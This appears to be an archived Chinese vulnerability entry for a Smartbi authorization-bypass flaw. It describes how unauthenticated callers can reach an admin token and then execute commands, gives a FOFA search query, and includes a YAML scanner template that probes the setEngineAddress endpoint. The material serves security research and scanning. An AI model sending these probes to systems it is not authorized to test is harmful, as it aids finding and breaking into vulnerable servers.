---
title: 'smartbi-address-auth-bypass: Smartbi 权限绕过漏洞'
cve: ''
severity: 高危
type: ''
vendor: smartbi
product: Smartbi
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/smartbi-address-auth-bypass.yaml
biupoc_url: https://poc.biu.life/ti/sdpgAvbQeN2KYzSBahEvx2-3SnR7qnqpq4dQDLCdB9_6SAx6ThWfKrADnWr61CtfXOjNlKAVA7rgDIxeZrbPJtMU9_L2dk98rojDlQ
references:
- https://bbs.chaitin.cn/topic/714
- https://www.secrss.com/articles/58121
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/Smartbi-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://zhuanlan.zhihu.com/p/656078515
- https://ho1l0w-by.github.io/2023/09/21/Smartbi%E7%B3%BB%E5%88%97%E6%BC%8F%E6%B4%9E%E8%AF%A6%E8%A7%A3%EF%BC%9A/
- https://www.snakin.top/posts/smartbi%E6%9D%83%E9%99%90%E7%BB%95%E8%BF%87%E6%BC%8F%E6%B4%9Ev11/
- https://www.cnblogs.com/hetianlab/p/17580446.html
- https://stack.chaitin.com/techblog/detail/142
- https://nosec.org/m/share/5070.html
- https://www.h3c.com/cn/d_202309/1930997_30003_0.htm
- https://vulners.com/cnvd/CNVD-2023-64853
- https://github.com/izj007/wechat/blob/main/articles/%5B%E5%B1%B1%E6%B5%B7%E4%B9%8B%E5%85%B3%5D-2023-8-3-%E3%80%90%E5%A4%8D%E7%8E%B0%E3%80%91Smartbi%20%E6%9D%83%E9%99%90%E7%BB%95%E8%BF%87%E6%BC%8F%E6%B4%9E%E8%AF%A6%E7%BB%86%E5%88%86%E6%9E%90.md
---

# smartbi-address-auth-bypass: Smartbi 权限绕过漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/sdpgAvbQeN2KYzSBahEvx2-3SnR7qnqpq4dQDLCdB9_6SAx6ThWfKrADnWr61CtfXOjNlKAVA7rgDIxeZrbPJtMU9_L2dk98rojDlQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Smartbi
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Smartbi是一款商业智能应用，提供了数据集成、分析、可视化等功能，帮助用户理解和使用他们的数据进行决策。在Smartbi受影响版本中存在权限绕过问题，未授权的攻击者可以通过 RMI 的方式调用 getPassword 接口获取管理员token信息。获取管理员权限后，可进入后台实现任意命令执行，进而对目标系统造成破坏或篡改窃取敏感信息。FOFA: app="SMARTBI"

## PoC

```yaml
id: smartbi-address-auth-bypass

info:
  name: Smartbi 权限绕过漏洞
  author: xpoc,ultimaste
  severity: high
  verified: true
  description: |
    Smartbi是一款商业智能应用，提供了数据集成、分析、可视化等功能，帮助用户理解和使用他们的数据进行决策。
    在Smartbi受影响版本中存在权限绕过问题，未授权的攻击者可以通过 RMI 的方式调用 getPassword 接口获取管理员token信息。获取管理员权限后，可进入后台实现任意命令执行，进而对目标系统造成破坏或篡改窃取敏感信息。
    FOFA: app="SMARTBI"
  affected: version <= V10
  solutions: https://www.smartbi.com.cn/patchinfo
  reference:
    - https://mp.weixin.qq.com/s/qwTzdnncx1rsswX04uFxCQ
    - https://mp.weixin.qq.com/s/Bqzk2i-zTABcNLvS7EnW3Q
    - https://stack.chaitin.com/techblog/detail?id=142
  tags: smartbi,bypass
  created: 2023/08/02

rules:
  r0:
    request:
      method: POST
      path: /smartbi/smartbix/api/monitor/setEngineAddress
      body: className=UserService&methodName=isLogged&params=[]
    expression: response.body.bcontains(b'smartbix.SmartbiXException')
  r1:
    request:
      method: POST
      path: /smartbix/api/monitor/setEngineAddress
      body: className=UserService&methodName=isLogged&params=[]
    expression: response.body.bcontains(b'smartbix.SmartbiXException')
expression: r0() || r1()
```

独立文件：[`pocs/2025/2025_smartbi-address-auth-bypass-smartbi-权限绕过漏洞.yaml`](../../pocs/2025/2025_smartbi-address-auth-bypass-smartbi-权限绕过漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/smartbi-address-auth-bypass.yaml
- https://bbs.chaitin.cn/topic/714
- https://www.secrss.com/articles/58121
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/Smartbi-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://zhuanlan.zhihu.com/p/656078515
- https://ho1l0w-by.github.io/2023/09/21/Smartbi%E7%B3%BB%E5%88%97%E6%BC%8F%E6%B4%9E%E8%AF%A6%E8%A7%A3%EF%BC%9A/
- https://www.snakin.top/posts/smartbi%E6%9D%83%E9%99%90%E7%BB%95%E8%BF%87%E6%BC%8F%E6%B4%9Ev11/
- https://www.cnblogs.com/hetianlab/p/17580446.html
- https://stack.chaitin.com/techblog/detail/142
- https://nosec.org/m/share/5070.html
- https://www.h3c.com/cn/d_202309/1930997_30003_0.htm
- https://vulners.com/cnvd/CNVD-2023-64853
- https://github.com/izj007/wechat/blob/main/articles/%5B%E5%B1%B1%E6%B5%B7%E4%B9%8B%E5%85%B3%5D-2023-8-3-%E3%80%90%E5%A4%8D%E7%8E%B0%E3%80%91Smartbi%20%E6%9D%83%E9%99%90%E7%BB%95%E8%BF%87%E6%BC%8F%E6%B4%9E%E8%AF%A6%E7%BB%86%E5%88%86%E6%9E%90.md
